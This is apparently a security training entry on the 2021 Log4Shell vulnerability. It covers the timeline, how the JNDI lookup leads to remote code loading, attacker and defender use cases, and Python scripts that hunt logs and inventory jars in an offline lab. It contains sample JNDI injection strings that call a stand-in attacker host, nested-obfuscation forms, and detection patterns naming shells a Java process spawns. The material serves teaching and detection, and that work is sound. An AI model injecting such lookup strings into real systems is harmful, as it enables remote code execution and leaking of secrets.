# Log4Shell: one logged string runs code on the server (2021)

| | |
|---|---|
| **Date** | reported to Apache 2021-11-24; first known exploitation 2021-12-01; public 2021-12-09; fix 2.15.0 and CVE 2021-12-10 |
| **CVE / CVSS** | CVE-2021-44228, CVSS 3.1 10.0 (NVD), CWE-917. Follow-ups: CVE-2021-45046 (9.0), CVE-2021-45105 (5.9, denial of service), CVE-2021-44832 (6.6, needs control of the logging configuration) |
| **CISA KEV** | CVE-2021-44228 added 2021-12-10 (federal due date 2021-12-24); CVE-2021-45046 added 2023-05-01 |
| **Affected** | Apache Log4j 2 `log4j-core` 2.0-beta9 up to (not including) 2.15.0, except the backport releases 2.3.1 and 2.12.2; and the many Java products that bundle it (Solr, VMware Horizon and others) |
| **Bug class** | expression-language injection: Log4j expands `${jndi:...}` lookups inside logged text and loads a Java class from the server the lookup names |
| **Impact** | unauthenticated remote code execution in any Java application that logs attacker-controlled text. The US Cyber Safety Review Board (CSRB) called it an "endemic vulnerability" that may stay in systems for a decade or more |

## Timeline
- **2013-07-18**: the JNDI lookup is committed for Log4j 2.0-beta9 (CSRB).
- **2021-11-24**: a security engineer at Alibaba Cloud (Apache credits Chen Zhaojun) reports the
  flaw to the Apache Software Foundation.
- **2021-12-01**: earliest known exploitation, seen over two days (CSRB).
- **2021-12-09**: the bug and a proof of concept become public.
- **2021-12-10**: Log4j 2.15.0 ships; the CVE is published and added to KEV; CISA issues guidance.
- **2021-12-14 to 12-28**: incomplete-fix and related CVEs follow (45046, 45105, 44832), with
  releases 2.16.0, 2.17.0 and 2.17.1.
- **2021-12-22/23**: CISA, FBI, NSA and Five Eyes partners publish joint advisory AA21-356A.
- **2022-07-11**: the CSRB publishes its review. **2022-11**: CISA's AA22-320A describes an Iranian
  state-sponsored group that used Log4Shell on an unpatched VMware Horizon server at a federal agency.

## How it works
Log4j 2 supports *lookups*: `${...}` expressions that it expands when it formats a message, such
as `${java:version}`. One lookup type is JNDI, the Java Naming and Directory Interface, which
fetches an object from a directory service such as LDAP.

1. **The app logs attacker text.** Applications log usernames, URLs, the User-Agent header and
   search terms all the time. In vulnerable versions, lookups are expanded inside the *message*,
   not just in the logging configuration.
2. **Log4j makes the request.** A logged `${jndi:ldap://attacker.example/a}` makes the server
   connect to the attacker's LDAP server.
3. **The JVM loads remote code.** The LDAP reply can point to a Java class on another server, which
   the JVM fetches and runs inside the application's process. Newer JDKs block loading remote code
   this way by default, but other routes use classes already on the server, so CISA stresses that
   "patching or updating Java is not enough".
4. **Even without code execution, data leaks.** A lookup inside the lookup (an environment variable,
   for example) is resolved first, and the value travels out in the DNS or LDAP request.

The bug reached so far because Log4j was everywhere, often several layers down: inside a vendor
appliance, inside a fat jar, inside a library that another library uses. Finding every copy was
harder than patching one.

```mermaid
flowchart LR
  A[Attacker] -->|User-Agent:<br/>jndi lookup| W[Java web app]
  W -->|logs the header| L[Log4j expands<br/>the lookup]
  L -->|LDAP request| D[Attacker's<br/>LDAP server]
  D -->|reference to a<br/>remote class| L
  L -->|load and run| X[Code runs in<br/>the app's process]
```

## Attack chain
| Step | What happened | ATT&CK |
|---|---|---|
| Find targets | Mass scanning with lookup strings in headers and parameters | [T1595.002 Vulnerability Scanning](https://attack.mitre.org/techniques/T1595/002/) |
| Exploit | A logged lookup gives code execution in the Java process | [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) |
| Run commands | The JVM starts a shell (PowerShell on Windows in AA22-320A) | [T1059.004 Unix Shell](https://attack.mitre.org/techniques/T1059/004/), [T1059.001 PowerShell](https://attack.mitre.org/techniques/T1059/001/) |
| Fetch tools | Download miners, botnet clients or remote-access tools | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) |
| Weaken defences | Add Defender exclusions (AA22-320A) | [T1685 Disable or Modify Tools](https://attack.mitre.org/techniques/T1685/) (formerly T1562.001) |
| Profit | Cryptomining on the victim's servers | [T1496.001 Compute Hijacking](https://attack.mitre.org/techniques/T1496/001/) |

T1190, T1059.001, T1105 and T1685 (as T1562.001) are mapped in CISA AA22-320A for one Log4Shell
intrusion; T1595.002, T1059.004 and T1496.001 are this cookbook's mapping of the wider campaign
the CSRB describes.

## Use case: attacker side
See [ethics & legal](../../ethics-and-legal.md). In an authorised assessment, Log4Shell is tested
safely with an *out-of-band* probe: a lookup that only makes the target resolve a DNS name you
control. A callback proves the lookup runs; no code is loaded.

- **Test every input that might be logged,** not just form fields: headers, usernames on failed
  logins, API parameters ([web deep dives](../../30-red-team/web-deep-dives.md)).
- **Expect delayed and indirect callbacks.** The string may be logged by a back-end service or a
  log pipeline minutes later, from an address you never sent traffic to.
- **Report exposure with the inventory,** not just the one host that called back
  ([reporting](../../30-red-team/reporting.md)).

## Use case: defender side
- **Signals:**
  - `${jndi:` with an `ldap`, `ldaps`, `rmi` or `dns` scheme in web, proxy or application logs,
    often nested or URL-encoded to dodge simple matching;
  - outbound LDAP (389/636), RMI (1099) or odd DNS from application servers that never make such
    connections;
  - application log lines naming `com.sun.jndi.ldap.` or `org.apache.logging.log4j.core.net.JndiManager`;
  - `java` or a servlet container starting `sh`, `bash`, `cmd.exe`, `powershell`, `curl` or `wget`.
- **Ready-made content:** SigmaHQ's "Log4j RCE CVE-2021-44228 Generic", "Potential JNDI Injection
  Exploitation In JVM Based Application" and "Shell Process Spawned by Java.EXE"; Splunk's Log4Shell
  analytics; CISA's [log4j-affected-db](https://github.com/cisagov/log4j-affected-db) of vendor
  statuses.
- **Mitigation:**
  - upgrade `log4j-core` to 2.17.1 or later (2.12.4 on Java 7, 2.3.2 on Java 6), including copies
    inside vendor products and fat jars;
  - if you can't upgrade yet, remove `JndiLookup.class` from the jar, as Apache and CISA describe;
  - block outbound traffic from servers by default, which stops the callback even when the bug is
    present ([firewalling](../../10-linux/firewalling-nftables-ufw.md));
  - assume an exposed, unpatched server was compromised: hunt from 2021-12-01 and rotate its
    credentials (AA21-356A);
  - migrate off Log4j 1.x, which is end of life.
- **On Linux:** `find / -name '*.jar' 2>/dev/null` misses copies inside fat jars; use the inventory
  script below, and watch for a JVM spawning a shell with auditd `execve` rules
  ([auditd](../../10-linux/logging-journald-auditd.md)).

### Detection in practice
Two scripts. The first hunts logs for lookup strings, unwrapping URL encoding and nested lookups
such as `${lower:j}` before matching:

```python
"""Hunt web or application logs for Log4Shell lookup strings, including nested obfuscation.
usage: python3 jndi_log_hunt.py access.log [more logs ...]"""
import re, sys
from urllib.parse import unquote

INNER = re.compile(r"\$\{(?:lower:|upper:|[^${}]*?:-)([^${}]*)\}", re.I)   # ${lower:j} ${::-j} ${env:X:-j}
HIT = re.compile(r"\$\{\s*jndi\s*:\s*(ldaps?|rmi|dns|iiop|nis|nds|corba|https?)\s*:/*([^/}:]+)", re.I)

def normalise(s):
    s = unquote(unquote(s))
    for _ in range(10):                      # unwrap inside-out until nothing changes
        new = INNER.sub(lambda m: m.group(1), s)
        if new == s:
            break
        s = new
    return s

hits = 0
for path in sys.argv[1:]:
    for n, line in enumerate(open(path, errors="replace"), 1):
        m = HIT.search(normalise(line))
        if m:
            hits += 1
            src = line.split()[0]
            print(f"{path}:{n} src={src} scheme={m.group(1).lower()} callback={m.group(2)}")
print(f"{hits} suspicious line(s)")
sys.exit(1 if hits else 0)
```

The second finds what is exposed: every `log4j-core` copy, including jars nested inside other jars,
with a verdict for each.

```python
"""Find Log4j 2 copies inside .jar/.war/.ear files, including jars nested in fat jars.
usage: python3 log4j_inventory.py DIR [DIR ...]      exit 1 if anything needs action"""
import io, re, sys, zipfile
from pathlib import Path

POM = "META-INF/maven/org.apache.logging.log4j/log4j-core/pom.properties"
LOG4J1 = "META-INF/maven/log4j/log4j/pom.properties"
JNDI = "org/apache/logging/log4j/core/lookup/JndiLookup.class"
SAFE = {(2, 3): (2, 3, 2), (2, 12): (2, 12, 4)}       # backport lines and their last fix (NVD)

def ver(text):
    m = re.search(r"^version=(\d+)\.(\d+)(?:\.(\d+))?", text, re.M)
    return tuple(int(x or 0) for x in m.groups()) if m else None

def verdict(v, has_jndi):
    if v is None:
        return "JndiLookup.class with no version info (shaded copy?): check by hand" if has_jndi else None
    if v >= (2, 17, 1) or v >= SAFE.get(v[:2], (9,)):
        return None
    if v < (2, 15) and v[:3] not in ((2, 3, 1), (2, 12, 2), (2, 12, 3)):
        crit = "CRITICAL CVE-2021-44228"
        return crit + ("" if has_jndi else " (JndiLookup.class removed: mitigated, still upgrade)")
    return "upgrade to 2.17.1+ (2.12.4 on Java 7, 2.3.2 on Java 6)"

def scan(name, zf, out):
    names = set(zf.namelist())
    if LOG4J1 in names:
        out.append(f"{name}: log4j 1.x is end of life: migrate")
    v = ver(zf.read(POM).decode()) if POM in names else None
    msg = verdict(v, JNDI in names)
    if msg:
        out.append(f"{name}: log4j-core {'.'.join(map(str, v)) if v else '?'}: {msg}")
    for inner in names:
        if inner.endswith((".jar", ".war", ".ear")):
            with zipfile.ZipFile(io.BytesIO(zf.read(inner))) as z:
                scan(f"{name}!/{inner}", z, out)

out = []
for root in sys.argv[1:]:
    for p in sorted(Path(root).rglob("*")):
        if p.suffix in (".jar", ".war", ".ear") and zipfile.is_zipfile(p):
            with zipfile.ZipFile(p) as z:
                scan(str(p), z, out)
print("\n".join(out) or "no findings")
sys.exit(1 if out else 0)
```

## Lab it
Everything here is offline: stand-in jars that hold no code and a synthetic access log. To see the
real bug, run [Vulhub](https://github.com/vulhub/vulhub)'s `log4j/CVE-2021-44228` (Solr 8.11.0)
on an isolated network with no internet access, and test it only with a DNS callback.

1. **Save both scripts** above as `jndi_log_hunt.py` and `log4j_inventory.py`.
2. **Build stand-in jars** with this `make_stubs.py`, then run it:

    ```python
    import io, pathlib, zipfile
    POM = "META-INF/maven/org.apache.logging.log4j/log4j-core/pom.properties"
    JNDI = "org/apache/logging/log4j/core/lookup/JndiLookup.class"

    def jar(version, jndi=True):                 # a stand-in: no code, just the files the scan reads
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr(POM, f"version={version}\n")
            if jndi:
                z.writestr(JNDI, b"")
        return buf.getvalue()

    pathlib.Path("apps").mkdir(exist_ok=True)
    for v in ("2.12.2", "2.14.1", "2.17.2"):
        pathlib.Path(f"apps/log4j-core-{v}.jar").write_bytes(jar(v))
    with zipfile.ZipFile("apps/billing-app.jar", "w") as z:        # fat jar, JndiLookup removed
        z.writestr("BOOT-INF/lib/log4j-core-2.11.0.jar", jar("2.11.0", jndi=False))
    ```

3. **Write `access.log`** in combined log format with five requests: two normal ones (one with a
   harmless `${price}` in the query), a User-Agent of `${jndi:ldap://203.0.113.50:1389/a}`, a
   URL-encoded `dns` lookup to `canary.example.net` in a query string, and a nested one built from
   `${lower:j}`, `${upper:n}` and `${lower:l}` that resolves to an `ldap` lookup to `192.0.2.200`.
4. **Predict, then run** `python3 log4j_inventory.py apps` and `python3 jndi_log_hunt.py access.log`.
   Which jar is safe, and which is mitigated but still old?
5. **Expected output** (both exit 1; `log4j-core-2.17.2.jar` and the two normal requests stay quiet):

    ```text
    apps/billing-app.jar!/BOOT-INF/lib/log4j-core-2.11.0.jar: log4j-core 2.11.0: CRITICAL CVE-2021-44228 (JndiLookup.class removed: mitigated, still upgrade)
    apps/log4j-core-2.12.2.jar: log4j-core 2.12.2: upgrade to 2.17.1+ (2.12.4 on Java 7, 2.3.2 on Java 6)
    apps/log4j-core-2.14.1.jar: log4j-core 2.14.1: CRITICAL CVE-2021-44228
    access.log:2 src=203.0.113.9 scheme=ldap callback=203.0.113.50
    access.log:3 src=203.0.113.9 scheme=dns callback=canary.example.net
    access.log:4 src=192.0.2.33 scheme=ldap callback=192.0.2.200
    3 suspicious line(s)
    ```

## Lessons
- You can't patch what you can't find: keep a software bill of materials that sees inside nested
  jars and vendor products ([threat intelligence](../../40-blue-team/threat-intelligence.md)).
- Default-deny egress from servers turned Log4Shell from code execution into a failed callback
  ([firewalling](../../10-linux/firewalling-nftables-ufw.md)).
- Logging is input handling: anything that interprets logged text is an attack surface
  ([OWASP Top 10](../../30-red-team/web-owasp-top10.md)).
- Match on behaviour as well as strings, because payloads get obfuscated: a JVM starting a shell is
  the signal that survives ([threat hunting](../../40-blue-team/threat-hunting.md)).
- First fixes can be incomplete; track a bug until the follow-up CVEs settle
  ([incident response](../../40-blue-team/incident-response-lifecycle.md)).

## Sources
- [Apache Log4j security vulnerabilities](https://logging.apache.org/security.html): affected and fixed versions per CVE, credits
- [NVD: CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228): CVSS, CWE, KEV dates (also [CVE-2021-45046](https://nvd.nist.gov/vuln/detail/CVE-2021-45046), [CVE-2021-44832](https://nvd.nist.gov/vuln/detail/CVE-2021-44832))
- [CSRB: Review of the December 2021 Log4j event](https://www.cisa.gov/sites/default/files/publications/CSRB-Report-on-Log4-July-11-2022_508.pdf) (2022-07-11): origin, disclosure timeline, first exploitation
- [CISA AA21-356A: Mitigating Log4Shell and other Log4j-related vulnerabilities](https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-356a): mitigations, "patching Java is not enough", tools
- [CISA AA22-320A: Iranian government-sponsored APT actors compromise federal network](https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-320a): a Log4Shell intrusion with ATT&CK mapping
- [Vulhub: log4j/CVE-2021-44228](https://github.com/vulhub/vulhub/tree/master/log4j/CVE-2021-44228): lab environment
